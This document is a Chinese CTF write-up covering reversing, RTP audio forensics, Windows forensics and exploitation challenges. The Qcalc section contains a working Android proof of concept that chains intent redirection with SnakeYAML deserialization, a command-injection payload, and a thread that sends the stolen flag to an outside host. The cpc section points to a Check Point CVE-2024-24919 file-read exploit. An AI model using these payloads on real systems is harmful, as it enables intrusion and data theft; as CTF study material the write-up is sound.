 uint8_t xor_list[]{0xe2, 0x8b, 0x55, 0x38, 0x69, 0xfa, 0x80, 0xc2, 0x64, 0x4e, 0x7f, 0xe7, 0x13, 0x06, 0x14, 0xc5, 0xc0, 0x13, 0xd3, 0x12, 0x6b, 0xbd, 0xf2, 0xc7, 0x88, 0x44, 0x3e, 0x09, 0xe8, 0xa3, 0x83, 0x30};

 unsigned char byte_606020[256] = {
 0x81, 0xF7, 0x22, 0x43, 0x9B, 0x91, 0xEF, 0x07, 0x54, 0x4F, 0x18, 0xCC, 0xED, 0xD1, 0xBF, 0xB3,
 0x0A, 0x91, 0x1A, 0x6F, 0x91, 0xE4, 0xB5, 0x37, 0x25, 0x90, 0x9C, 0xA6, 0x74, 0x07, 0xF1, 0xF0,
 0x55, 0x76, 0xC6, 0x1E, 0x5F, 0xC5, 0x77, 0x0E, 0x50, 0xEB, 0x9A, 0x16, 0x62, 0xDE, 0x25, 0xD0,
 0xC4, 0xD4, 0xF0, 0xD1, 0x73, 0x2B, 0xF7, 0x5D, 0x8F, 0x56, 0xBE, 0xEB, 0x03, 0x84, 0x31, 0x45,
 0xEB, 0x08, 0x79, 0x22, 0x72, 0x94, 0xDA, 0x62, 0x36, 0x75, 0xA9, 0x54, 0x3A, 0xE5, 0x3B, 0x41,
 0x93, 0xC2, 0xD3, 0xFF, 0x4B, 0x41, 0x43, 0x9C, 0xE2, 0x8F, 0x80, 0x30, 0xA2, 0xEF, 0xDB, 0xFF,
 0x32, 0x64, 0xFF, 0xC3, 0x2A, 0xB7, 0xB3, 0x47, 0x21, 0xB7, 0x7D, 0x98, 0x43, 0x3A, 0x8B, 0x6D,
 0x91, 0xB0, 0x93, 0x9D, 0xF9, 0x20, 0xCA, 0x32, 0x34, 0xF2, 0xE4, 0x28, 0xF8, 0x5C, 0x70, 0xE2,
 0x2F, 0x87, 0x46, 0xD4, 0x36, 0x6D, 0xC4, 0xD5, 0xA0, 0xE9, 0x01, 0xDA, 0x77, 0x5B, 0x0D, 0xB6,
 0xA0, 0x92, 0x9C, 0xCE, 0x49, 0x97, 0x62, 0x4F, 0xCE, 0xAA, 0x86, 0x1D, 0x36, 0xFD, 0x88, 0xEB,
 0x02, 0xB9, 0x6F, 0x32, 0x20, 0xFC, 0xA4, 0x9E, 0xA6, 0x9D, 0xD3, 0x85, 0x82, 0x93, 0xF0, 0xBC,
 0x27, 0xDB, 0xE4, 0x7F, 0xE6, 0x68, 0xBC, 0x6E, 0xE4, 0x12, 0xCA, 0xE3, 0x8D, 0xD9, 0x2D, 0x38,
 0x58, 0xF3, 0x70, 0x16, 0x75, 0x5C, 0x34, 0x04, 0x8C, 0x93, 0x0B, 0xF8, 0x58, 0xBB, 0x9F, 0x4F,
 0xB0, 0x2D, 0x66, 0x74, 0x23, 0xBE, 0x04, 0xC9, 0xE9, 0x71, 0x69, 0xB0, 0x6E, 0x62, 0x9E, 0xAE,
 0x03, 0x73, 0xCD, 0x29, 0x00, 0x23, 0x0E, 0x56, 0xFF, 0x50, 0xF8, 0x0E, 0xDD, 0x53, 0x3C, 0x1A,
 0x4C, 0xB2, 0x5A, 0x1F, 0xD4, 0x5B, 0xB0, 0xAF, 0xC9, 0xDD, 0x13, 0x06, 0x58, 0xF7, 0x38, 0x26};

 unsigned char byte_606120[288] = {
 0xB0, 0x82, 0x3F, 0xED, 0x59, 0xCC, 0x25, 0xFA, 0xDB, 0x0E, 0xDC, 0x79, 0x92, 0xF5, 0xC3, 0x3E,
 0xBC, 0xF0, 0xEA, 0x90, 0xF0, 0x92, 0x0D, 0x40, 0xBC, 0xCA, 0x7D, 0x4D, 0x2C, 0x7D, 0x6A, 0xFB,
 0xB6, 0xF0, 0xC1, 0x0A, 0xCF, 0x38, 0xA3, 0xFF, 0x8A, 0x02, 0xEA, 0xEC, 0x51, 0xFC, 0xD7, 0x8B,
 0xC8, 0x3D, 0x72, 0x74, 0x43, 0x64, 0xD6, 0x75, 0xFE, 0x1F, 0x9C, 0x40, 0x85, 0x28, 0x52, 0x15,
 0x90, 0x73, 0xA3, 0x5C, 0xEF, 0x92, 0x18, 0xD4, 0xB0, 0xEA, 0x23, 0x2B, 0x4E, 0x63, 0xA2, 0x57,
 0xAC, 0x63, 0x9B, 0x42, 0x96, 0x50, 0x4B, 0x1D, 0xD6, 0x51, 0x78, 0x5E, 0x4F, 0x2E, 0x1E, 0xB4,
 0x72, 0x53, 0xFE, 0x38, 0xE5, 0x46, 0x53, 0xC8, 0x93, 0xAA, 0x27, 0xE2, 0xAB, 0xB5, 0x51, 0xC3,
 0x10, 0x3F, 0xCD, 0x9D, 0xA1, 0x82, 0xFD, 0xC5, 0x49, 0xEB, 0x83, 0x0A, 0xE9, 0xB0, 0x09, 0x5B,
 0xD8, 0x1A, 0x44, 0x79, 0x26, 0x9D, 0x5C, 0x28, 0xF3, 0xBC, 0xB0, 0x29, 0xE3, 0xB2, 0xF2, 0xB6,
 0x56, 0xBF, 0xA7, 0x30, 0x8C, 0x10, 0xC7, 0x42, 0x6A, 0xBD, 0x09, 0xE1, 0xF4, 0xD6, 0x5C, 0x5E,
 0xA5, 0x7A, 0x4F, 0x49, 0x74, 0xD3, 0x45, 0x4B, 0x0B, 0xF9, 0x1D, 0xE9, 0xB9, 0x1E, 0xAA, 0xDE,
 0x3C, 0x45, 0xED, 0x59, 0xAD, 0x6F, 0x8B, 0xE7, 0x12, 0x9F, 0xFE, 0xF7, 0x90, 0x6E, 0xD9, 0xC4,
 0xFD, 0x56, 0xFD, 0x0B, 0xE1, 0xFD, 0x47, 0xF3, 0xD5, 0x5C, 0x6F, 0xBE, 0x34, 0x86, 0xF8, 0x9A,
 0xA0, 0x42, 0xAC, 0xBB, 0x72, 0x08, 0xB8, 0xCA, 0xA5, 0xA1, 0x44, 0x96, 0x7B, 0x6A, 0x1F, 0xDF,
 0x42, 0x6B, 0x6E, 0x75, 0xC7, 0xD0, 0x75, 0x72, 0xAC, 0xA5, 0xC4, 0xDB, 0x90, 0x55, 0x8D, 0xA4,
 0xD7, 0x38, 0xD7, 0x6C, 0xD1, 0xCA, 0x24, 0xE1, 0x69, 0x2D, 0x2A, 0x6A, 0xBD, 0x82, 0x8F, 0x4D,
 0xDD, 0xCC, 0xBB, 0xAA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};

 for (int i = 0; i < 8; i++)
 {
 for (int j = 0; j < 32; j++)
 {
 byte_606020[i * 32 + j] ^= xor_list[j];
 byte_606120[i * 32 + j] ^= xor_list[j];
 }
 }

 for (int j = 0; j < 256; j++)
 {
 printf("%02X ", byte_606020[j]);
 }

 printf("\n\n");

 for (int j = 0; j < 256; j++)
 {
 printf("%02X ", byte_606120[j]);
 }
 return 0;
}
/*
63 7C 77 7B F2 6B 6F C5 30 01 67 2B FE D7 AB 76 CA 82 C9 7D FA 59 47 F0 AD D4 A2 AF 9C A4 72 C0 B7 FD 93 26 36 3F F7 CC 34 A5 E5 F1 71 D8 31 15 04 C7 23 C3 18 96 05 9A 07 12 80 E2 EB 27 B2 75 09 83 2C 1A 1B 6E 5A A0 52 3B D6 B3 29 E3 2F 84 53 D1 00 ED 20 FC B1 5B 6A CB BE 39 4A 4C 58 CF D0 EF AA FB 43 4D 33 85 45 F9 02 7F 50 3C 9F A8 51 A3 40 8F 92 9D 38 F5 BC B6 DA 21 10 FF F3 D2 CD 0C 13 EC 5F 97 44 17 C4 A7 7E 3D 64 5D 19 73 60 81 4F DC 22 2A 90 88 46 EE B8 14 DE 5E 0B DB E0 32 3A 0A 49 06 24 5C C2 D3 AC 62 91 95 E4 79 E7 C8 37 6D 8D D5 4E A9 6C 56 F4 EA 65 7A AE 08 BA 78 25 2E 1C A6 B4 C6 E8 DD 74 1F 4B BD 8B 8A 70 3E B5 66 48 03 F6 0E 61 35 57 B9 86 C1 1D 9E E1 F8 98 11 69 D9 8E 94 9B 1E 87 E9 CE 55 28 DF 8C A1 89 0D BF E6 42 68 41 99 2D 0F B0 54 BB 16 

52 09 6A D5 30 36 A5 38 BF 40 A3 9E 81 F3 D7 FB 7C E3 39 82 9B 2F FF 87 34 8E 43 44 C4 DE E9 CB 54 7B 94 32 A6 C2 23 3D EE 4C 95 0B 42 FA C3 4E 08 2E A1 66 28 D9 24 B2 76 5B A2 49 6D 8B D1 25 72 F8 F6 64 86 68 98 16 D4 A4 5C CC 5D 65 B6 92 6C 70 48 50 FD ED B9 DA 5E 15 46 57 A7 8D 9D 84 90 D8 AB 00 8C BC D3 0A F7 E4 58 05 B8 B3 45 06 D0 2C 1E 8F CA 3F 0F 02 C1 AF BD 03 01 13 8A 6B 3A 91 11 41 4F 67 DC EA 97 F2 CF CE F0 B4 E6 73 96 AC 74 22 E7 AD 35 85 E2 F9 37 E8 1C 75 DF 6E 47 F1 1A 71 1D 29 C5 89 6F B7 62 0E AA 18 BE 1B FC 56 3E 4B C6 D2 79 20 9A DB C0 FE 78 CD 5A F4 1F DD A8 33 88 07 C7 31 B1 12 10 59 27 80 EC 5F 60 51 7F A9 19 B5 4A 0D 2D E5 7A 9F 93 C9 9C EF A0 E0 3B 4D AE 2A F5 B0 C8 EB BB 3C 83 53 99 61 17 2B 04 7E BA 77 D6 26 E1 69 14 63 55 21 0C 7D
❯
*/
```

流程：

srand(0x10000) rand 16个作为密钥

第十七个rand作为下一个srand的seed

后续rand 32字节作为最后密文xor的密钥

AES加密完与rand的32字节以及函数开头初始化的32字节进行XOR

最后的密文比对，'Congratulations! This is the correct flag!'是密文，第二块是+17开始比对，所以'!'后面跟着的空格要去除。

密文比对部分的代码：

```
.text:0000000000400B81 31 D8 xor eax, ebx
.text:0000000000400B83 88 85 1E FE FF FF mov [rbp+var_1E2], al
.text:0000000000400B89 0F B6 95 1E FE FF FF movzx edx, [rbp+var_1E2]
.text:0000000000400B90 48 8B 0D B1 5E 20 00 mov rcx, cs:off_606A48 ; "Congratulations! This is the correct fl"...
.text:0000000000400B97 8B 85 20 FE FF FF mov eax, [rbp+var_1E0]
.text:0000000000400B9D 48 98 cdqe
.text:0000000000400B9F 48 01 C8 add rax, rcx
.text:0000000000400BA2 0F B6 00 movzx eax, byte ptr [rax]
.text:0000000000400BA5 0F BE C0 movsx eax, al
.text:0000000000400BA8 39 C2 cmp edx, eax

.text:0000000000400BBE 31 D8 xor eax, ebx
.text:0000000000400BC0 88 85 1E FE FF FF mov [rbp+var_1E2], al
.text:0000000000400BC6 0F B6 95 1E FE FF FF movzx edx, [rbp+var_1E2]
.text:0000000000400BCD 48 8B 0D 74 5E 20 00 mov rcx, cs:off_606A48 ; "Congratulations! This is the correct fl"...
.text:0000000000400BD4 8B 85 20 FE FF FF mov eax, [rbp+var_1E0]
.text:0000000000400BDA 83 C0 11 add eax, 17
.text:0000000000400BDD 48 98 cdqe
.text:0000000000400BDF 48 01 C8 add rax, rcx
.text:0000000000400BE2 0F B6 00 movzx eax, byte ptr [rax]
.text:0000000000400BE5 0F BE C0 movsx eax, al
.text:0000000000400BE8 39 C2 cmp edx, eax ; 密文比对
```

解密：

## Buttferfly

"MMXEncod"为密钥

解密代码：

```
#include <iostream>
#include <windows.h>
#include <fstream>

uint64_t decrypt(uint64_t encrypted, uint64_t key)
{
 uint64_t v1 = 0;
 for (int i = 0; i < 8; i++)
 {
 uint8_t tmp1 = (encrypted >> (i * 8)) & 0xFF;
 uint8_t tmp2 = (key >> (i * 8)) & 0xFF;
 uint8_t tmp3 = (tmp1 - tmp2) & 0xFF;
 v1 |= ((uint64_t)tmp3) << (i * 8);
 }

 v1 = ((v1 >> 1) | ((v1 & 1) << 63));

 uint64_t v2 = 0;
 for (int i = 0; i < 4; i++)
 {
 uint16_t tmp1 = (v1 >> (i * 16)) & 0xFFFF;
 uint16_t tmp2 = ((tmp1 & 0xFF) << 8) | ((tmp1 >> 8) & 0xFF);
 v2 |= ((uint64_t)tmp2) << (i * 16);
 }

 return v2 ^ key;
}

int main()
{
 std::ifstream file("encode.dat", std::ios::binary);

 file.seekg(0, std::ios::end);
 size_t file_size = file.tellg();
 file.seekg(0, std::ios::beg);

 uint8_t *data = new uint8_t[file_size];

 file.read(reinterpret_cast<char *>(data), file_size);
 file.close();

 uint64_t key = 0;
 memcpy(&key, "MMXEncod", 8);

 uint8_t dec[1000]{};

 size_t p = 0;

 for (size_t i = 0; i < file_size - 2; i += 8)
 {
 if (i + 8 <= file_size - 2)
 {
 uint64_t block = *(uint64_t *)(data + i);
 uint64_t dec_block = decrypt(block, key);
 memcpy(dec + p, &dec_block, 8);
 p += 8;
 }
 else
 {
 memcpy(dec + p, data + i, file_size - 2 - i);
 p += file_size - 2 - i;
 }
 }

 printf("%s\n", dec);

 delete[] data;

 return 0;
}
```

# MISC

## 谍影重重6.0

根据报文80 80/80 00头部模糊搜索得知是RTP协议。RTP over udp协议在wireshark里默认不启用。

通过tshark和python编写脚本提取ssrc id和音频数据。ubuntu的tshark过期了，不能解析RTP，用wireshark的tshark。根据ssrc分别提取每个通信会话，做成wav。

parse_all_streams_fast.py

```
import subprocess
import shlex
import sys

file_handles = {}

def parse_tshark_output():
 """
 Executes a tshark command and processes its output stream in real-time,
 printing the SSRC and payload for each RTP packet.
 """
 # --- Configuration ---
 # The command line to execute.
 # IMPORTANT: Update the path to tshark.exe if it's different on your system.
 # This path assumes you are running this script from Windows Subsystem for Linux (WSL).
 # For native Windows, it would be "C:\Program Files\Wireshark\tshark.exe"
 # For native Linux/macOS, it might just be "tshark" if it's in your PATH.
 cmdline = '"/mnt/c/Program Files/Wireshark/tshark.exe" -r Data.pcap -T fields -e rtp.ssrc -e rtp.payload --enable-protocol rtp -Y rtp'

 # Using shlex.split() is a best practice for safely splitting the command
 # into a list of arguments, which is more robust than passing a single string.
 try:
 args = shlex.split(cmdline)
 except Exception as e:
 print(f"Error splitting command line: {e}")
 print("Please check for mismatched quotes in your command.")
 sys.exit(1)

 print(f"Executing command: {' '.join(args)}")
 print("--- Starting Real-time tshark Output ---")

 try:
 # We use subprocess.Popen to run the command. This is non-blocking.
 # - stdout=subprocess.PIPE: Redirects the command's standard output to a pipe we can read from.
 # - stderr=subprocess.PIPE: Redirects standard error for error checking.
 # - text=True: Decodes the output streams as text using the default system encoding.
 # - bufsize=1: Sets line-buffering, which is ideal for reading line-by-line.
 with subprocess.Popen(args, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, bufsize=1) as process:

 # This `for` loop iterates over the stdout of the tshark process.
 # It will read one line at a time, and it will wait ("block") until a
 # line is available. This is how we process the output "dynamically"
 # without waiting for the process to finish.
 for line in process.stdout:
 # Remove leading/trailing whitespace from the line.
 line = line.strip()

 # tshark with '-T fields' uses a tab character to separate columns.
 # We split only once to handle cases where the payload might have unexpected characters.
 parts = line.split('\t', 1)

 if len(parts) == 2:
 ssrc, payload = parts
 # print(f"SSRC: {ssrc.strip():<12} | Payload: {payload.strip()}")
 if ssrc not in file_handles:
 # Open a new file for this SSRC in append mode.
 filename = f"streams/stream_{ssrc}.raw"
 file_handles[ssrc] = open(filename, 'wb')
 print(f"[Info] Created new file for SSRC {ssrc}: {filename}")
 # Write the binary payload to the corresponding file.
 binary_payload = bytes.fromhex(payload.strip())
 file_handles[ssrc].write(binary_payload)

 elif line: # Don't print for empty lines
 print(f"[Warning] Could not parse line: {line}")

 # After the stdout stream is closed (i.e., tshark has finished),
 # we can read the entire stderr stream to see if any errors occurred.
 stderr_output = process.stderr.read()
 if stderr_output:
 print("\n--- Errors reported by tshark ---")
 print(stderr_output)
 print("---------------------------------")

 except FileNotFoundError:
 print(f"Error: Command not found: '{args[0]}'")
 print("Please ensure Wireshark is installed and the path in the script is correct.")
 except Exception as e:
 print(f"An unexpected error occurred: {e}")

if __name__ == "__main__":
 # Note: This script requires a file named 'Data.pcap' in the same directory.
 # If the file is missing, tshark will report an error.
 parse_tshark_output()
```

ffmpeg拼接wav

```
parse_all_streams_fast.py

for i in `ls *.raw`; do sox -t al -r 8000 -c 1 $i $i.wav; done
echo>wav_list.txt;for i in `ls streams/*.wav `; do echo "file '$i'" >> wav_list.txt; done
ffmpeg -f concat -safe 0 -i wav_list.txt -c copy output.wav
```

得到18小时的音频。

audacity 均衡器拉低低频（否则存在底噪，无法清除空白），清除空白 得到4h的音频。

WPS会员音频转文字得到字符串。

```
第九届全网杯2025震撼来袭，你准备好了吗？近日我部您解获一条秘密65，146631451427161661421466070，14566616014114514260711466660，14214371656514214470。
```

parse_all_streams_fast.py

parse_all_streams_fast_order.py

编写脚本按照八进制解码，读取从左能拼成的第一个ascii，得到压缩包密码。 5f3eb916bf08e610aeb09f60bc955bd8

```
data = list("651466314514271616614214660701456661601411451426071146666014214371656514214470")

def decode(some_string):
 return chr(int(some_string,8))

local = []
import string
flag = ""
while len(data) > 0:
 pop = data.pop(0)
 local.append(pop)
 thechr = decode(''.join(local))
 print(local,thechr)
 if thechr in string.ascii_letters + string.digits + "{}-_":
 local = []
 flag += thechr
 print(flag)

print("end",flag)
```

解压缩包

```
结合题目描述：经过我国执法部门的努力，终于在今年十月提取出了张纪星(系杜撰名字,与现实人员无关)被捕前布置的监听设备中的加密信息，据本人供述其曾恢复过我国一份绝密情报。
flag为情报所提及的详细时间和地址的md5值，即flag{md5(x年x月x日x时x分于x地)}。
说话人1
表兄，近日可好？上回托您带的廿四淡秋茶，家母嘱咐务必在辰时正过三刻前送到，切记用金丝锦盒装妥。此处潮气重，莫让干货受了霉。若赶得及时，可赶到菊花开前，便可让铺子开张。
说话人2
一切安好，我会按照要求准备好秋茶，我该送到何地。
说话人1
送至双鲤湖西岸南山茶铺，放右边第二个橱柜，莫放错。
说话人2
我已知悉。你在那边，可还安好？
说话人1
一切安好，希望你我二人早日相见。
说话人2
指日可待。茶叶送到了，但是晚了十日，茶铺看来只能另寻良辰吉日了。你在那边千万保重。
```

猜灯谜。

```
年月日：根据hint 搜索双鲤湖 事件，定位到金门战役->1949年10月24日
时分：辰时正过三刻->8时45分
地点：双鲤湖西岸南山茶铺

1949年10月24日8时45分于双鲤湖西岸南山茶铺
flag{2a97dec80254cdb5c526376d0c683bdd}
```

## Personal Vault

windows取证

用windbg找到问题进程personalVaultKernel.sys

0xc58d5517adb0 \Users\a\Desktop\aPersonalVault.exe

0xc58d5516f870 \Users\a\Desktop\aPersonalVault.exe

0xc58d5443fa30 \Users\a\Desktop\aPersonalVault.exe

应该就是分析这玩意了

加密文件好像在

0xcd80bca8a860 \mailslot_e60a23e2

0xc58d5518cba0 \mailslot_1359e83

然后发现有非预期，用filelocator pro直接可以搜到flag，UTF-16类型的文本，010直接text搜 flag{ 搜不到

## The_Interrogation_Room

GPT写出脚本直接运行

```
#!/usr/bin/env python3
import argparse
import hashlib
import itertools
import socket
import string
import sys

ROWS = [
 "11101001",
 "11101110",
 "00011101",
 "10001100",
 "10010101",
 "00001011",
 "10010100",
 "11111010",
 "00101011",
 "01011001",
 "10101111",
 "00111000",
 "10001010",
 "10000010",
 "11110111",
 "00001001",
 "01000010",
]

def build_queries(rows):
 queries = []
 for row in rows:
 idxs = [i for i, bit in enumerate(row) if bit == "1"]
 expr = f"S{idxs[0]}"
 for idx in idxs[1:]:
 expr = f"( ( {expr} ) == S{idx} ) == 0"
 queries.append(expr)
 return queries

QUERIES = build_queries(ROWS)
MASKS = []
for row in ROWS:
 mask = 0
 for idx, bit in enumerate(row):
 if bit == "1":
 mask |= 1 << idx
 MASKS.append(mask)

ANSWERS = [
 [bin(mask & secret).count("1") % 2 for mask in MASKS]
 for secret in range(256)
]

def solve_pow(challenge):
 prefix = "sha256(XXXX+"
 if not challenge.startswith(prefix) or ") == " not in challenge:
 raise ValueError(f"unexpected PoW challenge: {challenge}")
 suffix_part, digest = challenge[len(prefix):].split(") == ")
 alphabet = string.ascii_letters + string.digits
 suffix_bytes = suffix_part.encode()
 for candidate in ("".join(p) for p in itertools.product(alphabet, repeat=4)):
 test = hashlib.sha256(candidate.encode() + suffix_bytes).hexdigest()
 if test == digest:
 return candidate
 raise ValueError("PoW solution not found")

def decode_secret(observed):
 best = []
 best_dist = len(QUERIES) + 1
 for secret, expected in enumerate(ANSWERS):
 dist = sum(a != b for a, b in zip(expected, observed))
 if dist < best_dist:
 best = [secret]
 best_dist = dist
 elif dist == best_dist:
 best.append(secret)
 if best_dist > 2 or not best:
 raise ValueError(f"could not decode (dist={best_dist}, candidates={best})")
 if len(best) > 1:
 raise ValueError(f"ambiguous decode (dist={best_dist}, candidates={best})")
 return best[0], best_dist

def parse_response(line):
 if not line.startswith("Prisoner's response:"):
 raise ValueError(f"unexpected response line: {line}")
 value = line.split(":", 1)[1].strip()
 if value.endswith("!"):
 value = value[:-1]
 value = value.strip()
 if value == "True":
 return 1
 if value == "False":
 return 0
 raise ValueError(f"unknown boolean value: {value}")

def main():
 parser = argparse.ArgumentParser(description="Solve the interrogation room challenge")
 parser.add_argument("host", help="challenge host")
 parser.add_argument("port", type=int, help="challenge port")
 args = parser.parse_args()

 with socket.create_connection((args.host, args.port)) as sock:
 rfile = sock.makefile("r", encoding="utf-8", newline="\n", buffering=1)
 wfile = sock.makefile("w", encoding="utf-8", newline="\n", buffering=1)

 def recv_line():
 line = rfile.readline()
 if line == "":
 raise EOFError
 line = line.rstrip("\n")
 print(line)
 return line

 def send_line(msg):
 print(f"> {msg}")
 wfile.write(msg + "\n")
 wfile.flush()

 try:
 challenge = recv_line()
 except EOFError:
 print("connection closed before PoW", file=sys.stderr)
 return

 pow_answer = solve_pow(challenge)
 prompt = recv_line()
 if not prompt.startswith("Give me XXXX"):
 print("unexpected prompt after PoW", file=sys.stderr)
 send_line(pow_answer)

 round_idx = 0
 question_idx = 0
 responses = []

 while True:
 try:
 line = recv_line()
 except EOFError:
 break
 stripped = line.strip()
 if stripped == "Ask your question:":
 if question_idx >= len(QUERIES):
 raise ValueError("too many question prompts")
 query = QUERIES[question_idx]
 send_line(query)
 question_idx += 1
 continue
 if stripped.startswith("Prisoner's response:"):
 responses.append(parse_response(line))
 continue
 if stripped.startswith("Now reveal the true secrets"):
 if len(responses) != len(QUERIES):
 raise ValueError("unexpected number of answers")
 secret, dist = decode_secret(responses)
 print(f"[+] decoded round {round_idx + 1} with distance {dist}")
 answer_line = " ".join("1" if (secret >> i) & 1 else "0" for i in range(8))
 send_line(answer_line)
 responses.clear()
 question_idx = 0
 round_idx += 1
 continue

if __name__ == "__main__":
 main()
```

## Qcalc

目标是读取/data/data/com.qinquang.calc/flag-xxxxxxxx.txt

用jadx打开apk，保存为gradle工程，vscode copilot打开文件夹，gpt得到思路

大概原理：

题目程序MainActivity接收qiangcalc:// deeplink，如果expression包含intent:，则构造intent存在getIntent()上面

如果计算抛出异常，则将保存的Intent传入BridgeActivity

BridgeActivity检查固定的sha-256 token，然后startActivity将history.yml读写权限给到传入的Intent

HistoryActivity加载yaml使用SnakeYAML，所以存在反序列化漏洞，存在PingUtil类可反序列化执行命令

因此，让BridgeActivity打开我自己的Activity，然后往history.yml写入反序列化yml，再让他打开HistoryActivity触发反序列化yaml即可。

目标app无法访问互联网也无法写入sdcard，因此RCE将flag写入history.yml里，通过读取history.yml带出flag。

```
package com.example.qwb2025test;

import android.app.Activity;
import android.content.ContentResolver;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.net.HttpURLConnection;
import java.net.MalformedURLException;
import java.net.URL;
import java.net.URLConnection;
import java.nio.charset.StandardCharsets;

public class MyMainActivity extends Activity {

 private static final String TARGET_PACKAGE = "com.qinquang.calc";
 private static final String TOKEN = "aaf4b4eb2510cf9e";
 private static final long DELAY_MS = 1000L;
 private static final String YAML_PAYLOAD = "!!com.qinquang.calc.PingUtil\n"
 + "- \"127.0.0.1;echo \\\"$(echo 114513;ls /data/data/com.qinquang.calc/;cat /data/data/com.qinquang.calc/flag-*.txt)\\\" > /data/data/com.qinquang.calc/files/history.yml;#\"\n";

 @Override
 protected void onCreate(Bundle savedInstanceState) {
 super.onCreate(savedInstanceState);
 Intent incoming = getIntent();
 Uri data = incoming.getData();
 if (data != null && "content".equalsIgnoreCase(data.getScheme())) {
 Log.d("PoC", "onCreate: data "+data.toString());
 useContentResolver(data);
 handleBridgeInvocation(data);
 finish();
 return;
 }
 runStageOne();
 finish();
 }

 public static String convertStringToHex(String inputString) {
 StringBuilder hexStringBuilder = new StringBuilder();
 // Convert the string to a character array
 char[] charArray = inputString.toCharArray();

 // Iterate through each character
 for (char character : charArray) {
 // Get the integer ASCII value of the character
 int asciiValue = (int) character;
 // Convert the ASCII value to its hexadecimal string representation
 String hexValue = Integer.toHexString(asciiValue);
 if (hexValue.length() == 1){
 hexStringBuilder.append("0");
 }
 // Append the hexadecimal value to the StringBuilder
 hexStringBuilder.append(hexValue);
 }
 return hexStringBuilder.toString();
 }

 private void useContentResolver(Uri target) {
 try {
 ContentResolver resolver = getContentResolver();
 byte[] buffer = new byte[1024];
 try (java.io.InputStream stream = resolver.openInputStream(target)) {
 if (stream == null) {
 Log.e("PoC", "openInputStream returned null");
 return;
 }
 int read = stream.read(buffer);
 String flag = read > 0 ? new String(buffer, 0, read) : "";
 Log.d("PoC", "Flag chunk: " + flag);
 if(flag.length() > 0){
 new Thread(new Runnable() {
 @Override
 public void run() {
 try {
 Log.d(TAG, "run: exfil flag:"+flag);
 // must https
 URL url = new URL("https://httpbin.com/x/flag?flag="+convertStringToHex(flag));
 HttpURLConnection connection = (HttpURLConnection)url.openConnection();
 connection.setRequestMethod("GET");
 connection.setConnectTimeout(5000);
 connection.setReadTimeout(5000);
 int code = connection.getResponseCode();
 Log.d(TAG, "Exfil response: " + code);

 } catch (Exception e) {
 Log.e(TAG, "run: ", e);
 }

 }
 }).start();
 }
 }
 } catch (Exception e) {
 Log.e("PoC", "Error reading content URI", e);
 }
 }
 private void runStageOne() {
 storeFallbackToSelf();
 delay(this::triggerCrash);
 }

 private void handleBridgeInvocation(Uri historyUri) {
 poisonHistory(historyUri);
 storeFallbackForHistory();
 delay(this::triggerCrash);
 }

 private void storeFallbackToSelf() {
 String component = getPackageName() + "/" + MyMainActivity.class.getName();
 String fallback = "intent:#Intent;component=" + component + ";S.bridge_token=" + TOKEN + ";end";
 launchExpression(fallback);
 }

 private void storeFallbackForHistory() {
 String component = TARGET_PACKAGE + "/" + "com.qinquang.calc.HistoryActivity";
 String fallback = "intent:#Intent;component=" + component + ";S.bridge_token=" + TOKEN + ";end";
 launchExpression(fallback);
 }

 private void triggerCrash() {
 Log.d(TAG, "triggerCrash1: ");
 launchExpression("1/0");
 delay(this::exfilFlag);
 }
 private void triggerCrash2() {
 Log.d(TAG, "triggerCrash2: ");
 launchExpression("2/0");
// delay(this::exfilFlag);
 }
 private static final String TAG = "PoC";
 private void exfilFlag(){
 storeFallbackToSelf();
 delay(this::triggerCrash2);

 }
 private void poisonHistory(Uri target) {
 try (OutputStream os = openHistoryStream(target);
 OutputStreamWriter writer = new OutputStreamWriter(os, StandardCharsets.UTF_8)) {
 writer.write(YAML_PAYLOAD);
 writer.flush();
 } catch (Exception e) {
 Log.e("PoC", "Failed to write payload", e);
 }
 }

 private OutputStream openHistoryStream(Uri target) throws Exception {
 ContentResolver resolver = getContentResolver();
 OutputStream os = resolver.openOutputStream(target, "wt");
 if (os == null) {
 throw new IllegalStateException("Null OutputStream for " + target);
 }
 return os;
 }

 private void launchExpression(String expression) {
 Uri uri = new Uri.Builder()
 .scheme("qiangcalc")
 .authority("calculate")
 .appendQueryParameter("expression", expression)
 .build();
 Intent i = new Intent(Intent.ACTION_VIEW, uri);
 i.setFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP);
 Log.d("PoC", "launchExpression: "+uri.toString());
 i.setPackage(TARGET_PACKAGE);
 startActivity(i);
 }

 private void delay(Runnable action) {
 new Handler(Looper.getMainLooper()).postDelayed(action, DELAY_MS);
 }

 private void sendFlag(){

 }

}
```

打包apk发靶机运行。

## cpc

https://github.com/Praison001/CVE-2024-24919-Check-Point-Remote-Access-VPN/blob/main/exploit.py

poc可以任意文件读取。

https://cn-sec.com/archives/2798259.html 搭建靶机教程

本地搭建靶机路由器，看有哪些文件可以读取。

读取文件：/var/log/opt/CPsuite-R81.20/fw1/log/2025-10-18_000000.adtlog /var/log/opt/CPsuite-R81.20/fw1/log/2025-10-18_000000.adtloginitial_ptr

wget下载到路由器上，运行fw log ./2025-10-18_000000.adtlog 解析log

```
18:05:20 5 N/A 1 accept 192.168.1.157 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; ObjectName: ; ObjectType: ; ObjectTable: ; Operation: File Retrieved; Uid: ; Administrator: admin; Machine: f; FieldsChanges: ; session_id: ; Subject: File Operation; Audit Status: ; Additional Info: ca-bundle.crt; Operation Number: 33; Customer_Name: ; CMA_Name: ; MDS_Name: ; client_ip: 192.168.1.25; admin_level: ; ProductName: SmartDashboard; ProductFamily: Network;
